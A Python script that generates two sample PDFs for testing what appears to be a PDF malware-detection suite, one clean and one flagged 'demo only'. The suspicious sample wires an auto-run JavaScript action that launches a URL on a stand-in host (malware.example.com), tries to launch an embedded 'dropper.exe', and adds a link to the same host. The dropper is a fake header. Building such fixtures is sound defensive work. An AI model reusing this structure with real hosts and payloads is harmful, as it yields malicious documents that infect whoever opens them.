# -*- coding: utf-8 -*-
"""Generate a couple of harmless sample PDFs used to demo / test the suite."""
import os
import zlib

HERE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "samples")
os.makedirs(HERE, exist_ok=True)


def build(objects, version="1.7"):
    out = bytearray()
    out += ("%%PDF-%s\n" % version).encode()
    out += b"%\xe2\xe3\xcf\xd3\n"
    offsets = {}
    for num in sorted(objects):
        body = objects[num]
        offsets[num] = len(out)
        out += ("%d 0 obj\n" % num).encode()
        out += body if isinstance(body, bytes) else body.encode("latin-1")
        out += b"\nendobj\n"
    xref = len(out)
    out += ("xref\n0 %d\n" % (max(objects) + 1)).encode()
    out += b"0000000000 65535 f \n"
    for num in range(1, max(objects) + 1):
        if num in offsets:
            out += ("%010d 00000 n \n" % offsets[num]).encode()
        else:
            out += b"0000000000 65535 f \n"
    out += ("trailer\n<< /Size %d /Root 1 0 R >>\nstartxref\n%d\n%%%%EOF\n" % (max(objects) + 1, xref)).encode()
    return bytes(out)


def stream(data, extra=""):
    if isinstance(data, str):
        data = data.encode("latin-1")
    return b"<< /Length %d %s >>\nstream\n" % (len(data), extra.encode()) + data + b"\nendstream"


# --------------------------------------------------------------------- benign
content = b"BT /F1 14 Tf 72 720 Td (Quarterly report - Q3 2026) Tj ET"
benign = {
    1: b"<< /Type /Catalog /Pages 2 0 R >>",
    2: b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
    3: b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R "
       b"/Resources << /Font << /F1 5 0 R >> >> >>",
    4: stream(zlib.compress(content), "/Filter /FlateDecode"),
    5: b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
}
with open(os.path.join(HERE, "sample_clean.pdf"), "wb") as fh:
    fh.write(build(benign))

# ------------------------------------------------------- suspicious (demo only)
js = ('var s = unescape("%u0061%u0062%u0063");'
      'var x = String.fromCharCode(101,118,97,108);'
      'app.launchURL("http://malware.example.com/stage2.bin");'
      'this.exportDataObject({cName:"dropper.exe", nLaunch:2});')
dropper = b"MZ" + b"\x90" * 64 + b"This is a fake PE header for demonstration"
suspicious = {
    1: b"<< /Type /Catalog /Pages 2 0 R /OpenAction 5 0 R /Names 9 0 R >>",
    2: b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
    3: b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R "
       b"/Annots [6 0 R] /AA << /O 5 0 R >> >>",
    4: stream(zlib.compress(content), "/Filter /FlateDecode"),
    5: ("<< /S /JavaScript /JS (%s) >>" % js).encode("latin-1"),
    6: b"<< /Type /Annot /Subtype /Link /Rect [0 0 100 100] "
       b"/A << /S /URI /URI (http://malware.example.com/dropper.exe) >> >>",
    7: b"<< /Type /Filespec /F (dropper.exe) /UF (dropper.exe) /EF << /F 8 0 R >> >>",
    8: stream(dropper, "/Type /EmbeddedFile"),
    9: b"<< /Names [(dropper.exe) 7 0 R] >>",
}
with open(os.path.join(HERE, "sample_suspicious.pdf"), "wb") as fh:
    fh.write(build(suspicious))

print("samples written to", HERE)

